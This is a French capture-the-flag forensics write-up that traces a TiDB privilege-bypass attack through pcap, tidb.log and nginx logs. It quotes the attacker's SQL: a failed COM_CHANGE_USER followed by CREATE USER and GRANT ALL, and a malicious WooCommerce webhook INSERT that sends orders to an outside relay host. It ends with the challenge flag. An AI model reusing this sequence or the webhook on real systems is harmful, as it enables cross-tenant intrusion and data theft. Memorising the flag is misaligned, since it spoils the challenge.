# tidb ayayay (forensics, id 85)

## Contexte et énoncé

Thornwick Sites héberge des sites WordPress/WooCommerce. Chaque site possède
une base sur **SiteDB**, un cluster TiDB partagé. Chaque site a un compte
dédié (`su_<n>`) qui ne doit avoir de droits que sur son propre schéma
(`sdb_<n>`). Les clients sont administrateurs de leur WordPress et peuvent
donc installer des plugins, lesquels exécutent du PHP dans le conteneur du
site.

Le contrôle horaire de dérive des privilèges (`grant-drift`) a trouvé un
principal non provisionné, `wc_cache_sync@%`, avec des privilèges **globaux**.
Le SOC a conservé :

- une capture complète de 45 minutes du port SQL de `sitedb-sql-1`
  (`sitedb-sql-1-span-20261216T1748Z.pcapng`, 464 991 paquets) ;
- `tidb.log` du nœud SQL ;
- les logs d'accès nginx des quatre nœuds d'hébergement ;
- les journaux de provisioning, de vérification des identifiants, de backup ;
- le rapport `grant-drift` et l'inventaire des sites/comptes de service.

Le brief `CASE-HANDOFF.md` demande quatre éléments :

1. le **client responsable** (`customer_id`) ;
2. le **connection ID TiDB** de la première exécution d'une requête non
   autorisée par les droits du client (`connection_id`) ;
3. le **site altéré** (`site_id`) dont la configuration stockée a été modifiée
   via le principal non autorisé ;
4. la **cause racine** : le numéro d'issue TiDB amont du défaut produit
   (sans CVE), tel qu'indiqué dans les release notes publiques.

Format du flag :

```text
shellmates{<customer_id>_<connection_id>_<site_id>_<issue_number>}
```

## Vue d'ensemble de la chaîne d'attaque

L'histoire reconstituée est la suivante :

1. Le client **C-739904 (Corvane Studio)** exploite l'administration de ses
   deux sites WordPress (`corvanestudio.test` et `corvanestudioportfolio.test`)
   depuis l'adresse `198.51.100.73` pour installer et activer un plugin
   `perf-cache-tools`.
2. Ce plugin expose des endpoints REST (`/wp-json/pct/v1/diag` et
   `/wp-json/pct/v1/sync`) qui exécutent des requêtes SQL avec les
   identifiants de base du site (`su_2598` pour le premier site).
3. Il exploite un défaut TiDB : envoyer un `COM_CHANGE_USER` vers un compte
   inexistant (`nx_*`) après s'être authentifié avec `su_2598` laisse la
   connexion dans un état de session incohérent. Les contrôles de privilèges
   sont alors contournés et la même connexion peut exécuter des commandes
   globales (`SET GLOBAL`, `CREATE USER`, `GRANT ALL ... ON *.*`).
4. Le 18:06:02 UTC, sur la connexion **2100668**, le plugin crée
   `wc_cache_sync@%` et lui donne `ALL PRIVILEGES ON *.* WITH GRANT OPTION`.
5. Depuis le second site du même client (`corvanestudioportfolio.test`,
   conteneur `10.84.17.90`), le plugin se reconnecte avec ce principal global
   pour inventorier les schémas, exfiltrer des données de commandes et
   modifier la configuration WooCommerce d'un autre client.

## Étape 1 — Le signal de départ : le rapport `grant-drift`

```bash
cat evidence/grant-drift/grant-drift-20261216T1834Z.json
```

Extrait :

```json
{
  "generated_utc": "2026-12-16T18:33:56Z",
  "principals_observed": 61,
  "principals_expected": 60,
  "findings": [
    {
      "principal": "wc_cache_sync@%",
      "issue": "principal not in provisioning inventory or service-account register",
      "plugin": "mysql_native_password",
      "password_last_changed_utc": "2026-12-16 18:06:02",
      "global_privileges": [
        "SUPER", "CREATE_USER", "GRANT", "SELECT", "INSERT", "UPDATE",
        "DELETE", "DROP", "PROCESS", "SHUTDOWN"
      ],
      "severity": "high"
    }
  ]
}
```

Le rapport donne déjà l'heure clé : `password_last_changed_utc =
2026-12-16 18:06:02`. L'inventaire `service-accounts.csv` confirme que
`wc_cache_sync` n'est pas un compte de service légitime.

## Étape 2 — Retrouver la création du principal dans `tidb.log`

On cherche `wc_cache_sync` dans le journal du nœud SQL :

```bash
grep -n 'wc_cache_sync' evidence/sitedb-sql-1/tidb.log
```

On trouve deux lignes « CRUCIAL OPERATION » :

```text
[... 18:06:02.605 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="create user {wc_cache_sync@% password = ***}"] [user=]

[... 18:06:02.618 +00:00] [INFO] [session.go:4322] ["CRUCIAL OPERATION"]
  [conn=2100668] [schemaVersion=876]
  ["secure text"="GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION"]
  [user=]
```

Deux détails sautent aux yeux :

- la connexion **2100668** a exécuté `CREATE USER` puis `GRANT ALL ... ON *.*
  WITH GRANT OPTION` ;
- le champ `[user=]` est **vide**, alors que les opérations légitimes
  affichent `[user=svc_siteprov@10.84.22.40]` par exemple.

Il faut retrouver à qui appartient la connexion 2100668 et comment elle a
obtenu ce pouvoir.

## Étape 3 — Lire le pcap MySQL avec `tshark`

Le trafic MySQL des sites clients est en clair (le pcap contient les requêtes
et les réponses). Attention au fuseau horaire d'affichage : `capinfos` peut
afficher les heures en heure locale (CET, `+01:00`) et donner l'impression
d'un décalage d'une heure avec les logs ; le pcap et tous les logs sont bien
en UTC. On utilise donc `frame.time_utc` dans `tshark`. On peut extraire les
champs MySQL :

```bash
tshark -r evidence/sitedb-mirror/sitedb-sql-1-span-20261216T1748Z.pcapng \
  -Y 'mysql' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.command -e mysql.thread_id \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

Le message d'accueil du serveur contient le **Thread ID** MySQL, c'est-à-dire
le connection ID TiDB (`mysql.thread_id`). On peut donc mapper chaque
`[conn=NNNN]` de `tidb.log` vers un flux TCP (`tcp.stream`) du pcap. Par
exemple :

```bash
tshark -r ... -Y 'mysql.server_greeting' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e ip.dst -e mysql.thread_id | grep 2100668
```

Donne :

```text
175285  2026-12-16T18:06:02.597097Z  1554  10.84.22.11  3306  10.84.17.43  32787  2100668
```

La connexion 2100668 est le flux TCP 1554, venant de `10.84.17.43`.

### Le motif d'exploitation : `COM_CHANGE_USER` échoué

En cherchant les commandes MySQL `COM_CHANGE_USER` (command 17) vers des
comptes inexistants `nx_*`, on trouve exactement quatre tentatives, toutes
depuis `10.84.17.43` :

```bash
tshark -r ... -Y 'mysql.command==17 && mysql.user contains "nx_"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream \
  -e ip.src -e mysql.user
```

Résultat :

```text
689   17:55:41.643  nx_c472711c22e32479
1072  18:00:22.165  nx_9fc744be602abd68
1205  18:01:53.372  nx_cba67bd13590e29e
1554  18:06:02.598  nx_f51200a450364e18
```

Ces quatre flux correspondent respectivement aux connexions TiDB `2098938`,
`2099704`, `2099970` et `2100668`.

### Flux 1554 (conn 2100668) : création de `wc_cache_sync`

En filtrant sur ce flux :

```bash
tshark -r ... -Y 'tcp.stream==1554 && (mysql.command || mysql.login_request || mysql.server_greeting || mysql.response_code || mysql.error_code)' \
  -T fields -e frame.number -e frame.time_utc -e ip.src -e mysql.command \
  -e mysql.user -e mysql.schema -e mysql.query \
  -e mysql.response_code -e mysql.error_code -e mysql.error.message
```

On obtient la séquence clé :

```text
175287 18:06:02.597245  login_request  user=su_2598 schema=sdb_2598
175289 18:06:02.598      response 0x00 (OK)
175290 18:06:02.598749  cmd=17 (COM_CHANGE_USER) user=nx_f51200a450364e18 schema=sdb_2598
175291 18:06:02.604498      response 0xff / errno 1045
        Access denied for user 'nx_f51200a450364e18'@'10.84.17.43'
175292 18:06:02.605165  cmd=3  CREATE USER 'wc_cache_sync'@'%' IDENTIFIED BY 'Ch-UUD6w36k6tb6UyrvIB4MF'
175293 18:06:02.617286      response 0x00 (OK)
175294 18:06:02.617852  cmd=3  GRANT ALL PRIVILEGES ON *.* TO 'wc_cache_sync'@'%' WITH GRANT OPTION
175295 18:06:02.630457      response 0x00 (OK)
175296 18:06:02.630922  cmd=3  SELECT User, Host, plugin FROM mysql.user WHERE User = 'wc_cache_sync'
175297 18:06:02.632843      response (rows)
```

La connexion s'était authentifiée avec les identifiants du site
`corvanestudio.test` : `su_2598` / schéma `sdb_2598`. Juste après, un
`COM_CHANGE_USER` vers un utilisateur inexistant échoue (`Access denied`,
errno 1045). Puis, **sur la même connexion**, les commandes `CREATE USER` et
`GRANT ALL ON *.*` réussissent.

Le principal `wc_cache_sync` dispose maintenant de tous les privilèges
globaux, avec `GRANT OPTION`, et son mot de passe est visible dans la requête
en clair (`Ch-UUD6w36k6tb6UyrvIB4MF`, mot de passe à considérer comme
compromis). Une nouvelle connexion (stream 1555, frame 175307) se connecte
immédiatement en tant que `wc_cache_sync` et exécute `SELECT CURRENT_USER()`,
ce qui montre que le compte est opérationnel.

## Étape 4 — Comprendre le défaut TiDB et la première exécution hors privilèges

### Le mécanisme du bug

Dans MySQL, `COM_CHANGE_USER` permet de changer d'utilisateur sur une
connexion existante. Dans les versions TiDB affectées, le gestionnaire de
connexion modifie l'utilisateur courant et ferme/remplace le contexte de
session **avant** de terminer l'authentification. Si l'authentification du
nouvel utilisateur échoue (ici, utilisateur inexistant `nx_*`), TiDB renvoie
bien une erreur 1045 au client mais ne restaure pas l'ancien état de session.
La connexion reste dans un état incohérent ; le contexte utilisateur est vide
(les logs `tidb.log` montrent `[user=]`) et les contrôles de privilèges
subséquents sont contournés.

La preuve directe du bug est aussi visible dans le premier essai : après un
`COM_CHANGE_USER` refusé, la requête `SELECT CURRENT_USER()` échoue avec
`[err=..."Missing session variable when eval builtin"]` (frame 70994/70995,
conn 2098938), ce qui montre que les variables de session utilisateur ne sont
plus initialisées.

Le correctif upstream est décrit dans les **release notes publiques TiDB
8.5.8** (27 août 2026) :

> Fix the issue that `COM_CHANGE_USER` authentication failure might leave the
> connection in an inconsistent session state **#69691** @ bb7133

Le correctif (PR de restauration de session) sauvegarde l'ancien utilisateur,
l'ancienne base, le plugin d'authentification et l'ancien contexte avant
`COM_CHANGE_USER`, et les restaure si une étape d'authentification échoue.
Le défaut n'a pas de CVE ; le numéro d'issue listé dans les release notes
publiques est **69691**. Une mise à niveau vers TiDB 8.5.8 (ou une version
contenant le correctif) aurait évité l'exploitation.

### Chronologie des quatre tentatives

| Flux | Conn ID | Heure UTC | Utilisateur initial | Ce qui se passe |
|---:|---:|---|---|---|
| 689 | 2098938 | 17:55:41 | `su_2598` / `sdb_2598` | `SET GLOBAL max_allowed_packet` → **refusé** 1227 ; `COM_CHANGE_USER nx_c472...` → refusé 1045 ; `SELECT CURRENT_USER()` → erreur 1105. Premier essai, pas d'action hors privilèges réussie. |
| 1072 | **2099704** | 18:00:22 | `su_2598` / `sdb_2598` | `SET GLOBAL` → refusé 1227 ; `COM_CHANGE_USER nx_9fc7...` → refusé 1045 ; **`SET GLOBAL max_allowed_packet = 67108864` → OK**. Première exécution réussie d'une requête non permise. |
| 1205 | 2099970 | 18:01:53 | `su_2598` / `sdb_2598` | `CREATE USER IF NOT EXISTS 'su_2598'@'%'` et `GRANT USAGE ON *.*` d'abord refusés (1227 / 8121) ; après `COM_CHANGE_USER nx_cba6...` refusé, les deux mêmes statements **réussissent** (frames 134736-134739). |
| 1554 | 2100668 | 18:06:02 | `su_2598` / `sdb_2598` | `COM_CHANGE_USER nx_f512...` refusé ; **`CREATE USER 'wc_cache_sync'@'%'` + `GRANT ALL PRIVILEGES ON *.* ... WITH GRANT OPTION` → OK**. |

### Le flux 1072 (conn 2099704) en détail

C'est le flux qui répond au finding « First exercise of excess privilege » :

```text
118812 18:00:22.161993  login_request user=su_2598 schema=sdb_2598
118814 18:00:22.162598  OK
118815 18:00:22.163023  SELECT @@GLOBAL.max_allowed_packet
118817 18:00:22.164830  SET GLOBAL max_allowed_packet = 67108864
118818 18:00:22.165362  ERR 1227 Access denied; you need SUPER or SYSTEM_VARIABLES_ADMIN
118819 18:00:22.165905  COM_CHANGE_USER user=nx_9fc744be602abd68 schema=sdb_2598
118820 18:00:22.166193  ERR 1045 Access denied for user 'nx_9fc744be602abd68'@'10.84.17.43'
118821 18:00:22.166583  SET GLOBAL max_allowed_packet = 67108864
118822 18:00:22.172867  OK
```

Le journal serveur confirme l'exécution :

```text
[2026/12/16 18:00:22.165 +00:00] [WARN] ... Access denied; you need (at least one of) the SUPER or SYSTEM_VARIABLES_ADMIN privilege(s) ...
[2026/12/16 18:00:22.166 +00:00] [INFO] ... ["Change User"] ... user:nx_9fc744be602abd68 ... err="[server:1045]Access denied ..."
[2026/12/16 18:00:22.172 +00:00] [INFO] [set.go:170] ["set global var"] [conn=2099704] [name=max_allowed_packet] [val=67108864]
```

Le flux 689 (17:55:41) avait tenté la même chose mais le `SET GLOBAL` était
refusé et aucune requête hors privilèges n'avait réussi ensuite. Le premier
**exercice effectif** du privilège excédentaire est donc bien la connexion
**2099704** (flux 1072), à `18:00:22.172867 UTC`.

On notera qu'il ne faut pas confondre ce `SET GLOBAL` avec ceux du service
légitime `svc_tunables@10.84.22.55`, qui réapplique les variables globales
toutes les 10 minutes (par exemple conn 2099550 à 17:59:28 ou conn 2101274 à
18:09:28, tous deux depuis `10.84.22.55`). La connexion 2099704 vient, elle,
de `10.84.17.43`, un conteneur client, et suit un `COM_CHANGE_USER` échoué.

## Étape 5 — Identifier le client responsable

La connexion 2099704 s'authentifie avec `su_2598`. Dans
`evidence/inventory/sites.csv` :

```text
st-5c3a4a,C-739904,Corvane Studio,corvanestudio.test,basic,sites-node-06,su_2598,sdb_2598,active,2022-09-14
st-f131e9,C-739904,Corvane Studio,corvanestudioportfolio.test,basic,sites-node-08,su_2469,sdb_2469,active,2024-06-18
```

`su_2598` correspond au site `st-5c3a4a` (`corvanestudio.test`) du client
**C-739904** (Corvane Studio). Ce client possède également le second site
`st-f131e9` (`corvanestudioportfolio.test`).

On confirme le mapping interne grâce aux logs nginx : les requêtes de
loopback `/wp-cron.php` émises par `10.84.17.43` portent le Host
`corvanestudio.test` (nœud `sites-node-06`) et celles de `10.84.17.90`
portent le Host `corvanestudioportfolio.test` (nœud `sites-node-08`) :

```bash
grep -h '^10\.84\.17\.43 ' evidence/web-edge/sites-node-06-nginx-access.log | head -1
# 10.84.17.43 ... "POST /wp-cron.php..." ... "https://corvanestudio.test"
grep -h '^10\.84\.17\.90 ' evidence/web-edge/sites-node-08-nginx-access.log | head -1
# 10.84.17.90 ... "POST /wp-cron.php..." ... "https://corvanestudioportfolio.test"
```

### Comment le code PHP a été introduit

L'adresse externe `198.51.100.73` n'apparaît que sur les deux sites de
Corvane Studio. Sur le premier site `corvanestudio.test` :

```text
17:54:13 GET  /wp-login.php                                      200
17:54:23 POST /wp-login.php                                      302  (connexion admin réussie)
17:54:45 POST /wp-admin/update.php?action=upload-plugin          200
17:54:48 GET  /wp-admin/plugins.php?action=activate&plugin=perf-cache-tools%2Fperf-cache-tools.php
17:55:35 GET  /wp-admin/admin.php?page=pct-tools                 200
17:55:41 POST /wp-json/pct/v1/diag                               500  (1re tentative, stream 689)
18:00:15 GET  /wp-admin/admin.php?page=pct-tools                 200
18:00:22 POST /wp-json/pct/v1/diag                               200  (stream 1072)
18:01:45 GET  /wp-admin/admin.php?page=pct-tools                 200
18:01:53 POST /wp-json/pct/v1/diag?scope=account                 200  (stream 1205)
18:05:55 GET  /wp-admin/admin.php?page=pct-tools                 200
18:06:02 POST /wp-json/pct/v1/sync                               200  (stream 1554)
```

Le même utilisateur `198.51.100.73` fait ensuite la même chose sur le second
site `corvanestudioportfolio.test` à partir de 18:09:13 : connexion admin,
upload et activation du même plugin `perf-cache-tools`, puis appels aux
endpoints `/wp-json/pct/v1/sync?op=inventory` (18:10:42),
`?op=apply` (18:17:09) et `?op=export` (18:24:52).

Le plugin `perf-cache-tools` est donc le code PHP qui, exécuté dans le
conteneur du site, utilise les identifiants MySQL du site (`su_2598`) puis le
compte global créé (`wc_cache_sync`) pour parler à SiteDB. Le client derrière
cette activité est **C-739904**.

## Étape 6 — Ce que le principal non autorisé a modifié

On récupère toutes les connexions authentifiées avec `wc_cache_sync` :

```bash
tshark -r ... -Y 'mysql.login_request && mysql.user=="wc_cache_sync"' \
  -T fields -e frame.number -e frame.time_utc -e tcp.stream -e ip.src
```

Quatre sessions :

| Flux | Heure | Source | Usage |
|---:|---|---|---|
| 1555 | 18:06:02 | 10.84.17.43 (`corvanestudio.test`) | `SELECT CURRENT_USER()` juste après création |
| 1966 | 18:10:42 | 10.84.17.90 (`corvanestudioportfolio.test`) | inventaire : `information_schema.TABLES` + comptage de commandes sur 12 schémas `sdb_*` |
| 2507 | 18:17:09 | 10.84.17.90 | lecture de `sdb_2456`, puis **écriture** |
| 3145 | 18:24:42 | 10.84.17.90 | lecture/exfiltration des commandes et PII de `sdb_2652` et `sdb_3124` |

Le flux 2507 est le seul à effectuer des écritures. On extrait ses requêtes :

```bash
tshark -r ... -Y 'tcp.stream==2507 && mysql.query' \
  -T fields -e frame.number -e frame.time_utc -e mysql.query
```

On trouve notamment :

```sql
-- 293411  18:17:09.808
SELECT option_value FROM sdb_2456.wp_options
WHERE option_name = 'woocommerce_tillpoint_settings';

-- 293413
SELECT u.ID, u.user_login, u.user_email
FROM sdb_2456.wp_users u
INNER JOIN sdb_2456.wp_usermeta m
  ON m.user_id = u.ID AND m.meta_key = 'wp_capabilities'
WHERE m.meta_value LIKE '%administrator%';

-- 293415
SELECT webhook_id, status, name, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks;

-- 293417  18:17:09.816292  (frame suivant = OK)
INSERT INTO sdb_2456.wp_wc_webhooks
  (status, name, user_id, delivery_url, secret, topic,
   date_created, date_created_gmt, date_modified, date_modified_gmt,
   api_version, failure_count, pending_delivery)
VALUES
  ('active', 'Order sync', 1,
   'https://hooks.paynotify-relay.test/v2/n/4427abc384cf65985a9d',
   'HsKp4UzouA8p4KHY7JDSAPUlv6XyPW62',
   'order.created', NOW(), UTC_TIMESTAMP(), NOW(), UTC_TIMESTAMP(),
   3, 0, 0);

-- 293419  18:17:09.820286
DELETE FROM sdb_2456.wp_options
WHERE option_name = '_transient_woocommerce_webhook_ids_status_active';

-- 293421
SELECT webhook_id, status, topic, delivery_url
FROM sdb_2456.wp_wc_webhooks WHERE status = 'active';
```

C'est une modification persistante de la configuration WooCommerce du schéma
`sdb_2456` : ajout d'un webhook actif « Order sync » vers
`hooks.paynotify-relay.test` pour exfiltrer les commandes (`order.created`),
avec un secret partagé, et suppression du transient de cache correspondant
pour rendre le webhook immédiatement visible par WooCommerce.

L'inventaire `sites.csv` associe `sdb_2456` à :

```text
st-ac73d0,C-417374,Marrowby Outfitters,marrowbyoutfitters.test,commerce,sites-node-07,su_2456,sdb_2456,active,2022-03-01
```

Le site altéré est donc **`st-ac73d0`** (Marrowby Outfitters, client
C-417374). L'action HTTP correspondante est
`POST /wp-json/pct/v1/sync?op=apply` sur `corvanestudioportfolio.test` à
18:17:09 (200), ce qui recoupe parfaitement le pcap et `tidb.log`.

Les flux 1966 et 3145 montrent aussi de la reconnaissance et de
l'exfiltration en lecture :

- 1966 (18:10:42) : comptage de commandes pour 12 schémas commerce
  (`sdb_2456`, `sdb_2652`, `sdb_2997`, `sdb_3124`, `sdb_3833`, `sdb_3949`,
  `sdb_4249`, `sdb_4419`, `sdb_4455`, `sdb_4472`, `sdb_4516`, `sdb_4739`) ;
- 3145 (18:24:42) : lecture des 500 dernières commandes et coordonnées de
  facturation de `sdb_2652` (site `st-dbf7af`, Whitlow Cartography) et
  `sdb_3124` (site `st-8d2640`, Hollins Physio), plus les réglages
  `woocommerce_tillpoint_settings`.

Ces lectures ne changent pas la configuration ; le site dont la
configuration stockée a été modifiée reste `st-ac73d0`.

## Les quatre réponses

| # | Finding | Valeur | Preuve principale |
|---:|---|---|---|
| 1 | Client responsable | **C-739904** | `sites.csv` : `su_2598` -> `st-5c3a4a` `corvanestudio.test` ; logs nginx : `10.84.17.43` -> `corvanestudio.test` ; upload admin de `perf-cache-tools` par `198.51.100.73` |
| 2 | Première exécution hors privilèges | **2099704** | flux 1072 ; frames 118819/118820 `COM_CHANGE_USER` refusé, puis frames 118821/118822 `SET GLOBAL max_allowed_packet = 67108864` accepté ; `tidb.log` 18:00:22.172 `set global var conn=2099704` |
| 3 | Site altéré | **st-ac73d0** | flux 2507 ; frames 293417 (`INSERT INTO sdb_2456.wp_wc_webhooks`) et 293419 (`DELETE FROM sdb_2456.wp_options`) ; `sdb_2456` -> `st-ac73d0` Marrowby Outfitters |
| 4 | Cause racine (issue TiDB) | **69691** | release notes TiDB 8.5.8 : « Fix the issue that `COM_CHANGE_USER` authentication failure might leave the connection in an inconsistent session state #69691 » ; manifesté par les logs `[user=]` et les `COM_CHANGE_USER` refusés suivis de requêtes globales acceptées |

D'où le flag :

```text
shellmates{C-739904_2099704_st-ac73d0_69691}
```

## Pourquoi ça marche / leçons

- **Ne pas se fier au compte de service** : `wc_cache_sync` ressemble à un
  compte interne légitime, mais il est absent du registre
  `service-accounts.csv` et a été créé par une connexion cliente.
- **Corréler les identifiants à plusieurs niveaux** : `conn=2100668` dans
  `tidb.log` se retrouve dans le pcap via le `mysql.thread_id` du paquet
  d'accueil MySQL ; le flux TCP donne l'IP source `10.84.17.43`, que les logs
  nginx relient au site `corvanestudio.test` et donc au client C-739904.
- **Un `COM_CHANGE_USER` échoué n'est pas anodin** : dans les versions TiDB
  vulnérables, il laisse la session dans un état incohérent ; les statements
  suivants peuvent contourner les contrôles de privilèges. C'est un défaut
  produit (issue #69691, corrigé dans TiDB 8.5.8), pas une erreur de
  configuration de `su_2598`.
- **Distinguer les opérations légitimes des actions malveillantes** :
  - `svc_tunables@10.84.22.55` exécute des `SET GLOBAL` toutes les 10 minutes
    (17:49:28, 17:59:28, 18:09:28, ...), mais depuis l'IP de service
    `10.84.22.55` ; le `SET GLOBAL` de 18:00:22 vient de `10.84.17.43` et
    suit un `COM_CHANGE_USER` refusé.
  - `svc_backup@10.84.22.60` (conns 2101838/40/42/44/46) lit tous les schémas
    pendant le dump logique de 18:12:43 à 18:22:44 : c'est un backup légitime,
    pas une exfiltration.
  - `svc_credcheck@10.84.22.45` utilise normalement `COM_CHANGE_USER` pour
    vérifier les identifiants toutes les 10 minutes ; il faut chercher les
    échecs d'authentification sur des comptes aléatoires `nx_*` suivis
    d'activité SQL.
- **Lire aussi les logs web** : le pcap montre *comment* la base a été
  compromise, mais les logs nginx montrent *qui* a introduit le plugin PHP
  (`perf-cache-tools`) et sur quels sites.
- **Bon réflexe de vérification** : le schéma écrit (`sdb_2456`) appartient à
  un autre client (Marrowby Outfitters), pas à l'attaquant ; c'est le site
  victime dont la configuration a été changée.

## Scripts et notes

- `challenges/forensics/tidb-ayayay/solve.py` : reproduit l'analyse avec
  `tshark` et `csv`, vérifie le premier flux hors privilèges, le client, le
  site altéré et imprime le flag.
- `challenges/forensics/tidb-ayayay/notes.md` : table de correspondance des
  preuves (flux, connection IDs, frames, logs, schémas).
